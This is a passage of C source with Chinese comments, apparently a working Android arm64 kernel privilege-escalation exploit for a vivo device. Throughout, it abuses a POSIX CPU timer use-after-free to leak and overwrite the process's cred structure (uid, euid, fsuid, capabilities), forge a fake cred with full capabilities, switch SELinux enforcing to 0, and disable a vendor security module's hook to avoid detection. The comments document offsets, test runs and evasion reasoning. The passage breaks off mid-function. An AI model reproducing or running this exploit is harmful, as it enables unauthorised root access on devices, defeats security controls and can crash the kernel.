 * 默认必须 drain（参考实现的原话：不排空的话 buffer 一直满，后续 send()
 * 全 EAGAIN，喷洒连一个新页都抢不到）。
 * 但 --creds user 写的是 cred->user = 我们页内的假 user_struct：
 * 那个页一旦 drain 回 buddy，就可能被任何人重分配，
 * 而 cred->user 是长期存活的内核指针（current_user() 的 pipe/epoll 计数、
 * free_uid() 都走它）—— 那就是一个稳定的 UAF。
 * 所以 user 这一发写完后把页钉住，并由父进程驻留到底。
 */
static int g_hold_pages;

static int stage_write(unsigned long long target, int mode, const char *what,
		       unsigned char *raw, int max_attempts,
		       struct plant_res *out)
{
	struct plant_res r;

	if (max_attempts < 1)
		max_attempts = 1;
	for (int a = 1; a <= max_attempts; a++) {
		memset(&r, 0, sizeof(r));
		logf("[+] stage %s target=%#llx mode=%s attempt=%d/%d\n", what,
		     target, mode == 3 ? "usernode" :
		     (mode == 6 ? "selptr" : (mode == 4 ? "gridptr" :
		     (mode == 5 ? "m5" :
		     (mode == 2 ? "fake" : "zero")))),
		     a, max_attempts);
		run_plant(target, mode, &r, raw);
		if (r.ok) {
			if (out)
				*out = r;
			if (g_hold_pages)
				logf("[+] 保留喷洒页不 drain\n");
			else
				drain_pool();
			return 0;
		}
		logf("[-] stage %s miss (retry=%d)\n", what, r.retry);
		/*
		 * 【miss 的后果，必须说清】
		 * 这一发的 child 已经成了僵尸，它的 signal_struct 里那个
		 * timerqueue 节点【没有被删】。它将来只会在两种情况被 rb_erase：
		 *   a) 本进程退出 -> init 收尸
		 *   b) 后续某个 plant 又动到这棵树
		 * 两种都是“拿一个不是我们的节点去做 *(target) = pc”，
		 * 轻则写坏一个无关 8 字节，重则崩。
		 * 所以 miss 之后不要 exit，直接 reboot。
		 */
		drain_pool();
		if (!r.retry)
			break;      /* 停了僵尸就不能再打 */
	}
	logf("[-] stage %s exhausted\n", what);
	return -1;
}

/*
 * slide 不再需要。
 *
 * 所有写目标都走【直接映射别名】（见 ALIAS_* 注释）：arm64 KASLR 只随机化
 * 镜像的虚拟映射，不改物理加载地址，所以 .data 变量的线性别名是固定地址。
 * ghostkey 就是用这条路径把 selinux enforcing 写成 0 的。
 * g_slide 只在打屏和 site 自检里用到，缺了不影响任何写入。
 */
static int need_slide(void)
{
	return 0;
}

static int vr_mode(unsigned char *raw)
{
	unsigned long long target;

	target = ALIAS_SYS_EXIT_FUNCS;
	logf("=== vr: clear __tracepoint_sys_exit.funcs ===\n");
	logf("  target=%#llx (直接映射别名，与 KASLR 无关)\n", target);
	logf("  注意：shell 域读不到该地址，写入是否落地只能靠行为证伪\n");
	if (stage_write(target, 0, "vr-guard", raw, 3, NULL) != 0) {
		logf("[-] vr guard not cleared\n");
		return 1;
	}
	logf("[+] 8 字节 0 已发往 %#llx\n", target);
	return 0;
}

static int sel_mode(unsigned char *raw)
{
	unsigned long long target;

	/*
	 * 0 = sentinel: run_plant() resolves it to
	 * SELINUX_STATE_STATIC + slide + g_sel_off once the trace leak has produced the
	 * KASLR slide.  No linear-map alias delta is involved.
	 */
	int wmode = (g_sel_off == 0) ? 6 : 0;  /* -t 0 -> 非零 selptr payload */
	char ctx[160];

	target = 0;
	logf("=== sel: clear selinux enforcing ===\n");
	logf("  target=slide-relative selinux_state%+d payload=%s (resolved after the leak)\n",
	      g_sel_off, wmode == 6 ? "selptr" : "zero");
	for (int a = 0; a < 6; a++) {
		int ev;

		if (stage_write(target, wmode, "selinux", raw, 1, NULL) != 0)
			continue;
		ev = selinux_enforce();
		logf("  enforce=%d\n", ev);
		if (ev == 0) {
			ctx[0] = 0;
			if (read_first_line("/proc/self/attr/current", ctx,
					    sizeof ctx) >= 0 && ctx[0])
				logf("  context=%s\n", ctx);
			else
				logf("[!] /proc/self/attr/current 读失败（initialized 可能仍为 0）\n");
			logf("[+] PROVEN: selinux permissive\n");
			return 0;
		}
	}
	logf("[-] 没有证据：enforce 仍是 1 -> 落点没被证明\n");
	return 1;
}

/* 读一行（保留，rd_line 被其它地方用到时可直接用） */
__attribute__((unused))
static int rd_line(const char *path, char *out, size_t cap)
{
	int fd, n;

	out[0] = 0;
	fd = open(path, O_RDONLY);
	if (fd < 0)
		return -1;
	n = (int) read(fd, out, cap - 1);
	close(fd);
	if (n <= 0)
		return -1;
	out[n] = 0;
	out[strcspn(out, "\r\n")] = 0;
	return n;
}

static int zero_mode(unsigned long long target, unsigned char *raw)
{
	logf("=== zero: target=%#018llx value=0 ===\n", target);
	if (stage_write(target, 0, "zero", raw, 4, NULL) != 0)
		return 1;
	logf("[+] 已发往 %#llx\n", target);
	return 0;
}

/* /proc/<pid>/status 的 Uid: 行 = real effective saved fs */
static int read_proc_uids(pid_t pid, int out[4])
{
	char path[64], line[256];
	FILE *f;
	int n = 0;

	for (int i = 0; i < 4; i++)
		out[i] = -1;
	snprintf(path, sizeof path, "/proc/%d/status", (int) pid);
	f = fopen(path, "r");
	if (!f)
		return -1;
	while (fgets(line, sizeof line, f)) {
		if (!strncmp(line, "Uid:", 4)) {
			n = sscanf(line + 4, "%d %d %d %d", &out[0], &out[1],
				   &out[2], &out[3]);
			break;
		}
	}
	fclose(f);
	return n == 4 ? 0 : -1;
}

static int g_no_sel, g_full, g_with_sel, g_no_vr, g_vr_tries = 2;
static int g_with_vr, g_no_euid, g_only_uid;

/*
 * 同时拿 Uid 四元组和 State 字符。
 *
 * 为何要 State：vr.ko 有两种已知形态 —— 直接 SIGKILL，或者把进程冻成 T。
 * 只判“/proc 还在”会把冻住的进程误判成活着，而冻住其实和死了差不多（后面的
 * execve 永远不会发生）。
 */
static int read_proc_state(pid_t pid, int out[4], char *state)
{
	char path[64], line[256];
	FILE *f;
	int got_u = 0, got_s = 0;

	for (int i = 0; i < 4; i++)
		out[i] = -1;
	if (state)
		*state = '?';
	snprintf(path, sizeof path, "/proc/%d/status", (int) pid);
	f = fopen(path, "r");
	if (!f)
		return -1;
	while (fgets(line, sizeof line, f)) {
		if (!strncmp(line, "Uid:", 4)) {
			if (sscanf(line + 4, "%d %d %d %d", &out[0], &out[1],
				   &out[2], &out[3]) == 4)
				got_u = 1;
		} else if (!strncmp(line, "State:", 6)) {
			char *p = line + 6;

			while (*p == ' ' || *p == '\t')
				p++;
			if (state) {
				*state = *p;
				got_s = 1;
			}
		}
		if (got_u && (got_s || !state))
			break;
	}
	fclose(f);
	return got_u ? 0 : -1;
}

/*
 * 在 fd 上等一条 stage == want 的报告，其余 stage 直接丢掉。
 * 返回 0 = 拿到，-1 = 超时/EOF。
 */
static int read_st_stage(int fd, struct child_report *rep, int ms, int want)
{
	struct pollfd pf;

	for (;;) {
		ssize_t n;

		pf.fd = fd;
		pf.events = POLLIN;
		pf.revents = 0;
		if (poll(&pf, 1, ms) <= 0)
			return -1;
		n = read(fd, rep, sizeof(*rep));
		if (n != (ssize_t) sizeof(*rep))
			return -1;
		if (rep->magic != CHILD_MAGIC)
			return -1;
		if (rep->stage == want)
			return 0;
	}
}

/*
 * credleak：只验证“能不能拿到 holder 的 cred 地址”，【零内核写】。
 *
 * 为何单拎一个模式：leak 和 exploit 是两件独立的事，失败时的现象却很像
 * （都是“没变成 root”）。把它们捅在一个模式里，就永远分不清是解析错
 * 还是原语没中。这个模式不调 stage_write，所以可以无限次重跑。
 */
static int credleak_mode(unsigned char *raw)
{
	unsigned long long cred = 0, task = 0;
	pid_t H = -1;
	int go_fd = -1, st_fd = -1;
	int u[4];

	logf("=== credleak: 只做 kmem 迹解析，不写内核 ===\n");
	logf("    CRED_REQ=%#x CRED_ALLOC=%#x\n",
	     (unsigned) CRED_REQ, (unsigned) CRED_ALLOC);
	log_slabinfo_cred();
	prefill_timers(PREFILL_TIMERS);
	g_leak_mode = "root";
	cred = leak_cred(raw, &H, &go_fd, &st_fd, &task);
	if (!cred) {
		logf("[-] leak 失败。看上面的诊断：\n");
		logf("    窗口B hits=0        -> setresuid 没分配 cred\n");
		logf("    窗口B hits>1        -> 窗口里还有别的 cred 分配，需要再缩窗口\n");
		logf("    [hist] 里没 0xb8/0xc0 -> 尺寸常量不对，先跑 sites\n");
		return 1;
	}
	logf("[+] holder=%d cred=%#llx task=%#llx\n", (int) H, cred, task);
	if (read_proc_uids(H, u) == 0)
		logf("[+] 这个 pid 的 Uid 现在是: %d %d %d %d\n", u[0], u[1], u[2],
		     u[3]);
	logf("[+] 下面三发会打到这里：\n");
	logf("    cred+0x04 = %#llx  (uid/gid)\n", cred + 0x04);
	logf("    cred+0x14 = %#llx  (euid/egid)\n", cred + 0x14);
	logf("    cred+0x1c = %#llx  (fsuid/fsgid)\n", cred + 0x1c);
	logf("[i] 但 root 默认只打【第 1 行】那一发：uid=0 之后 holder 自己\n"
	     "    setresuid(0,0,0) 就能把 euid/suid/fsuid 一起变 0，不耗写。\n"
	     "    --full 才会把后两行也直写。\n");
	close(go_fd);
	close(st_fd);
	if (H > 0) {
		int wst = 0;

		kill(H, SIGKILL);
		for (int i = 0; i < 100; i++) {
			pid_t w = waitpid(H, &wst, WNOHANG);

			if (w == H || (w < 0 && errno != EINTR))
				break;
			usleep(5000);
		}
	}
	return 0;
}

/*
 * ================= sites：量出三个常量（零风险，可无限重跑） =================
 *
 * 这是参考实现 exploit/timer.c 的 dump_sites() 移植。它自己注释写得很清楚：
 *   "只 fork 一个子进程做 timer_create / setresuid / fork，再从 trace 里聚合出
 *    真实的分配调用点(low21)与 kmem 大小。不 execve、不建 4096 个 timer、
 *    不触发 UAF，跑完即退。用途：核对 TIMER_SITE_LOW21 / COPY_PROCESS_LOW21 /
 *    CRED_REQ 三个常量。"
 *
 * 【为何这个东西值得存在】
 *   我们上一次就是死在 CRED_REQ 上：拿 0xb0 去筛，而本机是 0xb8。
 *   有了这个探针，“常数到底是几”就是一行实测输出，而不是从 profile 或
 *   从别机型抄。
 *
 * 【三个动作对应三条分配路径】
 *   1) timer_create(CLOCK_PROCESS_CPUTIME_ID) -> do_timer_create -> k_itimer
 *   2) prctl(PR_SET_KEEPCAPS) / setresuid -> prepare_creds -> cred_jar
 *      （setresuid 同 uid 时会短路，PR_SET_KEEPCAPS 是无条件 prepare_creds，
 *        两个交替打，保证 cred_jar 一定被分配）
 *   3) fork -> dup_task_struct -> task_struct_cachep
 */
#define SITE_MAX 512

struct site_ent {
	unsigned long long low, req, alc;
	int cnt;
};

static void sites_bump(struct site_ent *tab, int *ntab, unsigned long long low,
		       unsigned long long req, unsigned long long alc)
{
	for (int k = 0; k < *ntab; k++)
		if (tab[k].low == low && tab[k].req == req && tab[k].alc == alc) {
			tab[k].cnt++;
			return;
		}
	if (*ntab >= SITE_MAX)
		return;
	tab[*ntab].low = low;
	tab[*ntab].req = req;
	tab[*ntab].alc = alc;
	tab[*ntab].cnt = 1;
	(*ntab)++;
}

static int sites_mode(unsigned char *raw)
{
	struct site_ent *tab = calloc(SITE_MAX, sizeof(*tab));
	int ntab = 0, i, j;
	long n;
	pid_t p;

	if (!tab)
		return 1;
	logf("=== sites: 只做分配点探针，不 execve、不触发 UAF ===\n");
	prefill_timers(64);
	trace_start();
	p = fork();
	if (p == 0) {
		timer_t t;
		pid_t g;

		pin(g_cpu);
		for (i = 0; i < 64; i++)
			(void) timer_create(CLOCK_PROCESS_CPUTIME_ID, NULL, &t);
		for (i = 0; i < 8; i++) {
			(void) syscall(SYS_setresuid, getuid(), getuid(),
				       getuid());
			(void) prctl(PR_SET_KEEPCAPS, 1, 0, 0, 0);
		}
		g = fork();
		if (g == 0)
			_exit(0);
		waitpid(g, NULL, 0);
		_exit(0);
	}
	if (p < 0) {
		trace_stop();
		free(tab);
		return 1;
	}
	waitpid(p, NULL, 0);
	usleep(20000);
	trace_stop();
	n = read_all_cpus(raw, 48u << 20);
	logf("[sites] trace bytes=%ld child=%d\n", n, (int) p);

	for (size_t o = 8; n > 0 && o + 32 <= (size_t) n; o += 4) {
		unsigned long long site = u64(raw, o);
		unsigned long long ptr = u64(raw, o + 8);
		unsigned long long req = u64(raw, o + 16);
		unsigned long long alc = u64(raw, o + 24);

		if (!is_kernel_ptr(ptr) || !is_kernel_ptr(site))
			continue;
		if (!req || req > (1ULL << 20) || alc > (1ULL << 20))
			continue;
		if (u32(raw, o - 4) != (unsigned) p)
			continue;
		sites_bump(tab, &ntab, site & 0x1fffffULL, req, alc);
	}

	for (i = 1; i < ntab; i++) {
		struct site_ent e = tab[i];

		for (j = i - 1; j >= 0 && tab[j].cnt < e.cnt; j--)
			tab[j + 1] = tab[j];
		tab[j + 1] = e;
	}
	logf("[sites] %d distinct alloc sites, top 20 by count:\n", ntab);
	for (i = 0; i < ntab && i < 20; i++)
		logf("[rec] low=%#07llx req=%#05llx alloc=%#05llx cnt=%d\n",
		     tab[i].low, tab[i].req, tab[i].alc, tab[i].cnt);

	logf("[sites] ---- verdict ----\n");
	{
		int hit_t = 0, hit_c = 0, hit_k = 0;

		for (i = 0; i < ntab; i++) {
			if (!hit_t && tab[i].req == TIMER_ALLOC &&
			    tab[i].alc == TIMER_ALLOC) {
				logf("[sites] timer low21 = %#llx （当前 TIMER_SITE_LOW21 = %#llx）%s\n",
				     tab[i].low, (unsigned long long) TIMER_SITE_LOW21,
				     tab[i].low == TIMER_SITE_LOW21 ? "OK" : "*** 不符 ***");
				hit_t = 1;
			}
			if (!hit_c && tab[i].alc == CRED_ALLOC &&
			    (tab[i].req == CRED_REQ || tab[i].req == CRED_REQ_ALT)) {
				logf("[sites] cred  req = %#llx low21 = %#llx cnt=%d\n"
				     "           当前 CRED_REQ=%#llx %s | CRED_SITE_LOW21=%#llx %s\n",
				     tab[i].req, tab[i].low, tab[i].cnt,
				     (unsigned long long) CRED_REQ,
				     tab[i].req == CRED_REQ ? "OK" : "*** 不符 ***",
				     (unsigned long long) CRED_SITE_LOW21,
				     tab[i].low == (unsigned long long) CRED_SITE_LOW21 ?
				     "OK" : "*** 不符 ***");
				hit_c = 1;
			}
			if (!hit_k && tab[i].alc == TASK_ALLOC) {
				logf("[sites] task  low21 = %#llx （当前 TASK_ALLOC = %#llx，"
				     "仅用于日志）cnt=%d\n",
				     tab[i].low, (unsigned long long) TASK_ALLOC,
				     tab[i].cnt);
				hit_k = 1;
			}
		}
		if (!hit_t)
			logf("[sites] timer NOT FOUND (req==alloc==%#llx)\n",
			     (unsigned long long) TIMER_ALLOC);
		if (!hit_c)
			logf("[sites] cred  NOT FOUND (alloc==%#llx, req in {%#llx,%#llx})\n",
			     (unsigned long long) CRED_ALLOC,
			     (unsigned long long) CRED_REQ,
			     (unsigned long long) CRED_REQ_ALT);
		if (!hit_k)
			logf("[sites] task  NOT FOUND (alloc==%#llx)\n",
			     (unsigned long long) TASK_ALLOC);
	}
	free(tab);
	return 0;
}

/*
 * ============ 已删：vr_precheck()——它是个假判据 ============
 *
 * 曾经写过这样一个探针：fork 一个子进程，让它调
 * setresuid(getuid(), getuid(), getuid())，子进程死 = vr 还活着。
 *
 * 【为何它是错的】内核里这个 syscall 什么也不做。
 *   __sys_setresuid() 先算 ruid_new / euid_new / suid_new
 *       ruid_new = !uid_eq(kruid, old->uid)
 *   三个全为 false 时直接 return 0，【不进 prepare_creds/commit_creds】。
 * 所以它既不分配 cred，也不改任何字段，更不会进到 vr 的钩子里。
 *
 * 【真机上的反证（就是 sites 那次）】子进程跑了 8 次 setresuid(u,u,u)，
 * 而 trace 里 cred 分配记录总共只有 1 条（fork 自己的 copy_creds）。
 * 如果它真走了 convert 路径，就该看到 8 条 0xb8。
 *
 * 【后果（实测）】
 *   vr_precheck: 试探子进程正常退出 -> sys_exit 钩子已不干活
 *   [+] 发 'G' 给 holder（setresuid(0,0,0)）
 *   [-] 没收到 holder#2 -> 它在提权那一刻消失了
 * 假阳性把一次真正的提权变成了白白送命。
 *
 * 【结论】vr 那发是真正的“不可回读”，没有廉价代理人。
 * 不要去伪造判据，而是【让它变得不需要】—— 全直写，不调任何 setuid 系
 * syscall，vr 就根本没有触发条件。见下面的 root_mode()。
 */

/*
 * ================= root：全直写，不碰任何 setuid 系 syscall =================
 *
 * 【定下的依据是两次实跑】
 *
 *   第一次（只写 uid）：
 *     Uid: 0 2000 2000 2000              <- 写落地了
 *     [root] 提权前 内核态 Uid: 0 2000 2000 2000  State=S   <- 还活着
 *     [+] 发 'G' - setresuid(0,0,0)
 *     [-] 没收到 holder#2 -> 它在提权那一刻消失了
 *
 *   第二次（先清 vr 再写 uid，vr 那发看着中了）：
 *     同上：uid=0 活着，一调 setresuid 就消失
 *
 * 两个结论，都能从日志直接读出来：
 *   1. cred->uid = 0 本身【不会】被杀 —— 写完之后进程 State=S。
 *   2. 唯一会被杀的动作是【 setuid 系 syscall】本身。
 *
 * 所以正确结论不是“先清 vr 再提权”，而是【根本不提权】：
 * 直接把 euid/suid/fsuid 也写成 0，全程不发任何 setuid 系 syscall，
 * vr.ko 就根本没有触发条件，也就不需要赌那发不可回读的写。
 *
 * 【代价对比】
 *   旧路：2 发，但第 1 发（vr）不可回读  -> 实际是 1 发能验 + 1 发盲赌
 *   新路：3 发，每一发都能用 /proc 回读    -> 3 发全可验
 * 多 1 发 plant 的风险，换掉一次“不知道中没中”的盲赌。
 *
 * 【为何直写 euid 比 setresuid 更安全】
 *   setresuid 会走 prepare_creds -> commit_creds，那是一整条带
 *   LSM/tracepoint/审计钩子的完整路径；我们只改内存里的 8 字节，
 *   不经过任何钩子。这就是 vr.ko 看不到我们的原因。
 *
 * 【为何不需要 suid】
 *   Uid 四元组里 fsuid 参与文件访问判定，euid 参与信号/权限判定，
 *   suid 只在 setuid() 恢复时用。我们不发 setuid，所以 suid 留着原值无害。
 *   --full 才把它也写 0。
 *
 * 【cred 偏移的出处】不是猜的：
 *   pd2304-5.15.197.conf   cred.copy_size = 176 = 0xb0  （【别的构建的值】）
 *                          cred.caps_offset = 48 = 0x30
 *                          task_struct.cred = 1944 = 0x798
 *
 *   PD2304 实测（sites 探针）：cred 分配是 req=0xb8 alloc=0xc0，
 *   即本机内置开了 CONFIG_KEYS（cred 尾部多 4 个 key 指针 = 32 字节）。
 *   多出来的字段全在【尾部】，前面的 uid/……/cap_permitted 一字不变：
 *     0x00 usage | 0x04 uid 0x08 gid | 0x0c suid 0x10 sgid
 *     0x14 euid | 0x18 egid | 0x1c fsuid 0x20 fsgid | 0x24 securebits
 *     0x28 cap_inh | 0x30 cap_permitted | 0x38 cap_eff | 0x40 cap_bset
 *   caps_offset=0x30 反过来确认前面没有 CONFIG_DEBUG_CREDENTIALS 的
 *   magic 字段。所以 uid 必在 0x04，与 0xb0/0xb8 无关。
 *
 * 【--full】再加 suid（4 发）；【--only-uid】只打第一发（1 发）。
 */
/* ---------------- --creds 选择性打点（2026-11-30） ---------------- */
/*
 * 为什么要它：cred 的六个可写字段里，uid 和 user 是【必须成对】改的
 * （vr 判据 ② 比 user->uid == cred->uid），euid/fsuid 必须改，
 * cap_bset 决定 exec 之后 shell 里还有没有 caps。硬编码的 --only-uid
 * 无法表达“只打 euid+fsuid”，所以改成掩码。
 *
 * 位与字段（偏移全部来自 image/vivo_derive.txt 的 BTF 实测）：
 *   uid    cred+0x04   一次 8 字节覆盖 uid+gid
 *   suid   cred+0x0c   覆盖 suid+sgid
 *   euid   cred+0x14   覆盖 euid+egid
 *   fsuid  cred+0x1c   覆盖 fsuid+fsgid
 *   bset   cred+0x40   cap_bset；置 0 => exec 后拿不到任何 caps
 *   user   cred+0x80   写 node 自指，指向我们页内的假 user_struct
 */
#define CR_UID   (1u << 0)
#define CR_SUID  (1u << 1)
#define CR_EUID  (1u << 2)
#define CR_FSUID (1u << 3)
#define CR_BSET  (1u << 4)
#define CR_USER  (1u << 5)
#define CR_UROOT (1u << 7)
#define CR_FAKE  (1u << 6)	/* 整块伪造 cred：写 task->cred（mode 4） */
/*
 * CR_CAPEFF：往【真 cred】的 cap_effective 里塞位。
 *
 * 写点故意错开 4 字节：target = cred+0x34，写入值 = node（页内 node 地址）。
 *
 *   cred: 0x30           0x34          0x38           0x3c
 *         [cap_permitted] [cap_effective]
 *          cap[0]  cap[1]   cap[0]  cap[1]
 *         └────┴──────┴─────┴──────┴────┘
 *             ↑ 8 字节写在这里（0x34~0x3b）
 *
 *   节点地址高 32 位恒为 0xffffff80..0xffffffbf
 *   ⇒ cap_effective.cap[0] = 0xffffffXX
 *   ⇒ 位 8..31 全部置位，确定性包括
 *        bit16 CAP_SYS_MODULE（init_module 只要这一个）
 *        bit21 CAP_SYS_ADMIN
 *   ⇒ cap_effective.cap[1]（0x3c）没被碰，仍为 0
 *      所以不会触发 vr 的 !(caps >> 41)
 *
 * 为什么这一发安全：pc = node ⇒ RB_EMPTY_NODE(node) 成立 ⇒
 *   rb_next() 立即返回 NULL ⇒ rb_leftmost=NULL，与 pc=0 同一等级。
 *
 * 为什么不需要 uid 0：cap_capable() 只看 cred->cap_effective，
 *   边界集（CapBnd=0x8000c0）只限制 exec 推导与 capset 提升。
 *   所以只要不 exec、不 setresuid，vr 根本不会跑。
 */
#define CR_CAPEFF (1u << 8)

/*
 * ==================== 整块假 cred（沿参考项目路线）====================
 *
 * 【为什么这一块可行，而 mode 4 必死】
 *   参考项目 exploit/timer.c 的做法是把假 cred 【直接铺在 node 上】：
 *       run_plant(g_child_task + OFF_TASK_CRED, 2, ...)
 *   rb_erase 写 *(task+OFF_TASK_CRED) = node，所以 task->cred == node，
 *   而 node 是合法 pc（RB_EMPTY_NODE 短路 -> rb_leftmost=NULL）。
 *   我们之前把假 cred 放在 page+0x1f00，那 != node，必然把
 *   rb_leftmost 写成垃圾 -> 100% 死。位置错了，不是原语不行。
 *
 * 【参考项目的 payload（原样）】
 *   c[k] 落在 node + 8k，假 cred 基址 = node：
 *     c[0] = node                      自指 -> RB_EMPTY_NODE
 *     c[1] = 0                         rb_right
 *     c[2] = target                    rb_left == &task->cred
 *     c[3] = 0xffffffff00000000        egid=0, fsuid=(uid_t)-1  ★决定性
 *     c[4] = 0                         fsgid=0, securebits=0
 *     c[5..9] = FULLCAP                5 个 cap 集全满
 *     c[15..18] = 假 tsec / root_user / init_user_ns / (ucounts) / init_groups
 *
 * 【两个决定性细节】
 *   1) fsuid = 0xffffffff（不是 0）。设 0 时 setresuid 会走权限检查失败
 *      的回退路径，cred 看似装上但 getuid() 不变。参考项目文档原文：
 *      “在此之前所有 plant 都报告成功，但子进程始终是 uid=2000 ——
 *        就是这一行的问题。”
 *   2) cap_bset 也是 FULLCAP ⇒ exec 之后 caps 不丢。这是我们唯一的
 *      “root shell + caps”通道（只写 cap_effective 的 capeff 路径做不到）。
 *
 * 【FULLCAP 为什么是 0x1ffffffffff】
 *   bit 0..40。含 CAP_DAC_OVERRIDE(1)、CAP_SETUID(7)、CAP_SYS_MODULE(16)、
 *   CAP_SYS_ADMIN(21)、CAP_MAC_OVERRIDE(32)、CAP_MAC_ADMIN(33)、
 *   CAP_SYSLOG(34)、CAP_BPF(39)。
 *   上限卡在 40 是因为 vr 判据里有 !(caps >> 41)。
 */
#define FULLCAP_U 0x1ffffffffffULL


static unsigned g_creds_mask;
static int g_creds_given;
/* `one --what X`：单发隔离测试用，X 是单个字段名 */
static const char *g_one_what;

static int creds_bit(const char *s)
{
	if (!strcmp(s, "uid") || !strcmp(s, "gid"))		return CR_UID;
	if (!strcmp(s, "suid") || !strcmp(s, "sgid"))		return CR_SUID;
	if (!strcmp(s, "euid") || !strcmp(s, "egid"))		return CR_EUID;
	if (!strcmp(s, "fsuid") || !strcmp(s, "fsgid"))	return CR_FSUID;
	if (!strcmp(s, "bset") || !strcmp(s, "bnd"))		return CR_BSET;
	if (!strcmp(s, "user"))				return CR_USER;
	if (!strcmp(s, "rootuser") || !strcmp(s, "uroot"))	return CR_UROOT;
	if (!strcmp(s, "capeff") || !strcmp(s, "cap"))	return CR_CAPEFF;
	if (!strcmp(s, "cred") || !strcmp(s, "fake"))		return CR_FAKE;
	if (!strcmp(s, "all"))	return CR_UID | CR_SUID | CR_EUID | CR_FSUID;
	return 0;
}

/* "--creds euid,fsuid"；返回无法识别的名字个数 */
static int creds_parse(const char *s, unsigned *mask)
{
	char buf[128], *p, *q;
	int bad = 0;

	snprintf(buf, sizeof buf, "%s", s);
	for (p = buf; p && *p; p = q) {
		int b;

		q = strchr(p, ',');
		if (q)
			*q++ = '\0';
		while (*p == ' ' || *p == '\t')
			p++;
		b = creds_bit(p);
		if (b)
			*mask |= (unsigned) b;
		else if (*p)
			bad++;
	}
	return bad;
}

static int read_proc_caps(pid_t pid, unsigned long long *eff,
			  unsigned long long *prm, unsigned long long *bnd)
{
	char path[64], line[512];
	FILE *f;
	unsigned long long e = ~0ULL, p = ~0ULL, b = ~0ULL;

	snprintf(path, sizeof path, "/proc/%d/status", (int) pid);
	f = fopen(path, "r");
	if (!f)
		return -1;
	while (fgets(line, sizeof line, f)) {
		if (!strncmp(line, "CapEff:", 7))
			e = strtoull(line + 7, NULL, 16);
		else if (!strncmp(line, "CapPrm:", 7))
			p = strtoull(line + 7, NULL, 16);
		else if (!strncmp(line, "CapBnd:", 7))
			b = strtoull(line + 7, NULL, 16);
	}
	fclose(f);
	if (eff)
		*eff = e;
	if (prm)
		*prm = p;
	if (bnd)
		*bnd = b;
	return (e != ~0ULL && p != ~0ULL && b != ~0ULL) ? 0 : -1;
}

/*
 * ============ 没命中时【必须挂住】，不能退出 ============
 *
 * 每一发 plant 都会在僵尸的 signal_struct 里留一个【悬挂 rb 节点】：
 *   de_thread 的 exchange_tids + release_task 把 pid unhash 掉
 *   -> posix_cpu_timer_del 里 pid_task() 返回 NULL -> 提前 return
 *   -> timerqueue_del 没跑 -> rb 节点还挂在【已经释放的 k_itimer 页】里。
 *
 * 只要这个僵尸被 reap：
 *   release_task -> exit_itimers -> cleanup_timers -> timerqueue_del
 * 内核就会拿那块已释放页当 rb_node 走 rb_erase。
 * 命中时那页是我们自己的 socket 缓冲，内容可控所以能活；
 * **没命中时那是别人/已回收的页 —— 必崩。**
 *
 * 而僵尸只在本进程退出时才会被 reparent 给 init 并被 reap。
 * 所以【本进程不能退出】。
 *
 * 2026-12-02 实测：5 次里有 2 次就是在打印"没落地，停"之后
 * 进程退出、僵尸被 reap 的一瞬间整机死机。
 */
static void hold_forever(const char *why)
{
	sigset_t set;

	logf("\n");
	logf("===============================================================\n");
	logf("[!] %s\n", why);
	logf("[!] 内核里现在有一个悬挂 rb 节点。\n");
	logf("[!] 本进程一旦退出，僵尸会被 init reap：\n");
	logf("[!]   release_task -> exit_itimers -> timerqueue_del\n");
	logf("[!]   -> 拿已释放页当 rb_node -> 大概率 kernel panic。\n");
	logf("[!]\n");
	logf("[!] 所以本进程将【永久挂住】，并忽略 INT/TERM/HUP。\n");
	logf("[!] 要收尾：先确认没有别的植入在跑，然后 adb reboot。\n");
	logf("===============================================================\n");

	signal(SIGINT, SIG_IGN);
	signal(SIGTERM, SIG_IGN);
	signal(SIGHUP, SIG_IGN);

	sigemptyset(&set);
	for (;;) {
		/* 把死循环的功耗压到最低；收到非忽略信号也会立刻再睡回去 */
		sleep(3600);
	}
}

static int root_mode(unsigned char *raw)
{
	enum { S_SEL, S_VR, S_FSUID, S_EUID, S_SUID, S_UID, S_BSET, S_USER,
	       S_UROOT, S_CAPEFF, S_FAKE, S_N };
	static const struct {
		const char *what;
		unsigned long long off;
		int alias;	/* 0 = cred+off   1 = selinux   2 = vr funcs */
		int chk;	/* 校验 Uid 第几段；-1 = 不可回读 */
		int wmode;	/* 0 = 写 0；3 = 写 node（根 g_uroot_pc）*/
	} st[S_N] = {
		{ "selinux enforcing = 0", 0x00, 1, -1, 0 },
		{ "vr __tracepoint_sys_exit.funcs = 0", 0x00, 2, -1, 0 },
		{ "cred->fsuid / fsgid = 0", 0x1c, 0, 3, 0 },
		{ "cred->euid / egid = 0", 0x14, 0, 1, 0 },
		{ "cred->suid / sgid = 0", 0x0c, 0, 2, 0 },
		{ "cred->uid / gid = 0", 0x04, 0, 0, 0 },
		{ "cred->cap_bset = 0", 0x40, 0, -1, 0 },
		{ "cred->user = 页内假 user_struct", 0x80, 0, -1, 3 },
		{ "cred->user = 真 root_user", 0x80, 0, -1, 3 },
		{ "cred->cap_effective |= 0xffffffXX",
		  0x34, 0, -1, 3 },
		{ "task->cred = 页内假 cred",
		  OFF_TASK_CRED, 3, -1, 4 },
	};
	int plan[S_N], np = 0;
	unsigned long long cred = 0, task = 0;
	pid_t H = -1;
	int go_fd = -1, st_fd = -1;
	int u[4];
	int post_ok = 0;
	int holder_gone = 0;
	int rc = 1;

	logf("=== root: 直写 cred 拿 root（默认 4 发："
	     "uid -> euid -> fsuid -> user）===\n");
	logf("    user 那发写一个非 0 指针，\n");
	logf("    它是 execve 能活下来的前提：vr 判据② 比 user->uid == cred->uid\n");
	logf("    不打 user 就 exec => SIGKILL(9)\n");
	logf("    写 0 只能降不能升 => CapEff 默认仍为 0\n");

	/*
	 * enforcing 与“能不能把 uid 写成 0”无关：SELinux 没有 setuid 这个权限位，
	 * setresuid 走的是纯 DAC 检查（新值∈{ruid,euid,suid,fsuid} 即可）。
	 * enforcing 真正影响的是拿完 uid 0 之后那个 shell 的域边界（能不能读
	 * /data 下某些东西、能不能 ptrace），那是“用”的问题，不是“拿”的问题。
	 */
	if (selinux_enforce() == 1)
		logf("[i] enforcing=1：不影响改 cred，但随后的 shell 仍受域限制。\n"
		     "    要越过域限制再用 --with-sel。\n");

	prefill_timers(PREFILL_TIMERS);
	g_leak_mode = "root";
	cred = leak_cred(raw, &H, &go_fd, &st_fd, &task);
	if (!cred) {
		logf("[-] cred leak failed\n");
		return 1;
	}
	logf("[+] holder=%d cred=%#llx task=%#llx cred_jar=%#x\n", (int) H,
	     cred, task, cred_jar_objsize());
	if (cred < 0xffff000000000000ULL || (cred & 3ULL)) {
